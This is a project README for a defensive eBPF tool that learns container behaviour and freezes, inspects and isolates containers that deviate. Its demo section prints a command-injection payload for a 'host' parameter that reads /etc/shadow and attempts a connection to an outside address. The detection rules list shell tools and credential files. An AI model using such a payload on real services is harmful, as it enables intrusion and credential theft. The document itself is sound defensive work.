# ebpf-container-self-healer

[![ci](https://github.com/TashfikS/ebpf-container-self-healer/actions/workflows/ci.yml/badge.svg)](https://github.com/TashfikS/ebpf-container-self-healer/actions/workflows/ci.yml)
![python](https://img.shields.io/badge/python-3.11%2B-blue)
![eBPF](https://img.shields.io/badge/eBPF-bpftrace-orange)
![license](https://img.shields.io/badge/license-MIT-green)

A runtime security monitor for containers. It uses eBPF to **learn** what each container normally does (programs,
files, outgoing connections). In **enforcement** mode, when a container steps outside that baseline, it **freezes**
the container through its cgroup within tens of milliseconds, **collects forensics** while nothing can move, and
**cuts it off** from every network.

## Why

Alert-only tools (Falco and others) tell you about a break-in after the attacker has had seconds or minutes. By the
time someone reads the alert, data is gone and tracks are cleaned. Freezing first gives you a stopped container with
the evidence intact. The attacker's processes stay in memory, mid-instruction, for an analyst to examine.

## Demo: a real command-injection attack, stopped before exfiltration

```bash
uv sync
uv run selfheal demo        # builds a vulnerable lab + the eBPF sensor, learns, attacks, responds, cleans up (~1 min)
```

The lab is a small web service with a command-injection bug in `/ping?host=`. The demo learns it for 15 seconds,
confirms normal traffic raises nothing, then sends this attack:

```text
/ping?host=127.0.0.1; cat /etc/shadow > /tmp/loot; sleep 2; python3 -c "import socket; socket.create_connection(('203.0.113.10', 4444), 3)"
```

Output from a real run (`demo-output.txt`):

```text
📚 baseline: {'selfheal-lab': {'open': 39, 'exec': 2}}
--- 5 s of normal traffic in enforcement mode (should be silent) ---
incidents during normal traffic: 0

⚠️  selfheal-lab: [low] new-file /tmp/*
⚠️  selfheal-lab: [high] new-process /usr/bin/cat /etc/shadow
🧊 froze selfheal-lab 30.5 ms after the triggering event
🔌 disconnected selfheal-lab from selfheal-net
📁 forensics saved to incidents/20261210-114934-selfheal-lab

  timeline: {'frozen_after_ms': 30.5, 'forensics_after_ms': 259.8, 'isolated_after_ms': 389.0}
  files the attacker left: ['A /tmp/loot']
  exfil connection to 203.0.113.10 attempted: no — frozen first
```

The attacker read `/etc/shadow`, but the container was frozen during the `sleep 2`, so the exfiltration connection
never happened. The full incident report, with the process tree, TCP sockets and filesystem diff, is in
[`incidents/20261210-114934-selfheal-lab/report.md`](incidents/20261210-114934-selfheal-lab/report.md).

| Result | Value |
|---|---|
| Time from malicious `execve` to frozen container | **30–65 ms** across runs |
| Evidence collected / network cut | ~0.3–0.8 s / ~0.4–1.0 s after the trigger |
| False positives during normal traffic after learning | 0 |
| Exfiltration attempts that completed | 0 |

## How it works

```mermaid
flowchart LR
  subgraph kernel [Linux kernel]
    T1[execve tracepoint]
    T2[openat tracepoint]
    T3[TCP SYN_SENT tracepoint]
  end
  subgraph sensor ["sensor container (privileged, bpftrace)"]
    S[probes.bt + sensor.py<br/>cgroup id → container]
  end
  subgraph host [selfheal daemon]
    B[Baseline<br/>learn mode]
    D[Detector<br/>score in 10 s window]
    R[Responder]
  end
  T1 & T2 & T3 --> S -- "JSON events" --> B
  S --> D --> R
  R -- "FREEZE id" --> S
  R -- "docker diff · network disconnect" --> X[("incidents/")]
```

1. **Observe.** `bpftrace` attaches to the `execve`, `openat` and `inet_sock_set_state` tracepoints. Each event carries
   the cgroup id, which the sensor maps to a container. Only containers labeled `selfhealer.watch=true` are reported.
2. **Learn.** Events become a per-container profile of programs, normalized file paths (`/proc/1234/stat` →
   `/proc/*/stat`, random temp names → `/tmp/*`) and destinations.
3. **Score.** In enforcement mode, anything outside the baseline is a finding:
   - **high** (10): a shell or attack tool (`sh`, `curl`, `nc`, `python`, `cat`…), a sensitive file (`/etc/shadow`,
     `/root/.ssh`, `docker.sock`, service-account secrets…), or a connection to a public IP
   - **medium** (3): any other new program, or a new connection inside the network
   - **low** (1): any other new file

   One high finding, or 10 points within 10 seconds, triggers a response.
4. **Respond.** Write `1` to the container's `cgroup.freeze`. This is the kernel switch `docker pause` uses, but
   without the round trip through `dockerd`. Then save the process tree, open files, TCP sockets and `docker diff`
   while everything is stopped, and disconnect the container from every network. It stays frozen for an analyst.

## Use it on your own containers

```bash
docker run -d --label selfhealer.watch=true --name api my-api:latest   # opt in, per container

uv run selfheal learn   --seconds 300 --baseline baseline.json         # record normal behaviour
uv run selfheal enforce --baseline baseline.json                       # respond to deviations
uv run selfheal enforce --baseline baseline.json --alert-only          # log only, don't freeze
uv run selfheal replay tests/fixtures/attack_events.jsonl --baseline tests/fixtures/baseline.json
```

To release a frozen container, run `echo 0 > /sys/fs/cgroup/docker/<id>/cgroup.freeze` from a privileged container.

**Requirements:** Docker that allows `--privileged --pid=host --cgroupns=host`, with cgroup v2. Tested on Docker
Desktop (Linux host, kernel 7.0 linuxkit).

## Safety

- The responder **refuses to act on any container without the `selfhealer.watch=true` label**, and a test checks this.
- `lab/` is **deliberately vulnerable** (command injection). The demo binds it to 127.0.0.1 only and removes it
  afterwards. Don't deploy it.

## Tests

```bash
uv run pytest -q     # 7 tests, no Docker or root needed
```

The tests replay a **real event capture** from the sensor (`tests/fixtures/attack_events.jsonl`) through the detector,
check the scoring window and path normalization, and drive the responder against a fake Docker. They confirm the order
freeze → forensics → isolate, and that unlabeled containers are refused.

## Limitations

- The baseline is a set of exact programs, paths and destinations. A container that legitimately runs new commands
  later (cron jobs, migrations) needs a longer learning window or a manual allowlist.
- An attacker who stays inside the learned behaviour, for example by abusing the app's own code paths, won't stand out.
- `bpftrace` is used for readability. A production sensor would use compiled CO-RE eBPF programs with ring buffers.
- Docker only, no Kubernetes integration.

## Layout

```text
sensor/        probes.bt (eBPF tracepoints) · sensor.py (cgroup → container, FREEZE/PROCS commands) · Dockerfile
src/selfheal/  baseline.py · detector.py (rules + scoring) · responder.py (freeze, forensics, isolate)
               daemon.py (talks to the sensor) · cli.py (demo, learn, enforce, replay)
lab/           deliberately vulnerable demo service
incidents/     a sample incident from a real run (report.md + report.json)
```

A beginner-friendly walkthrough is in [EXPLANATION.md](EXPLANATION.md). Licensed under MIT.
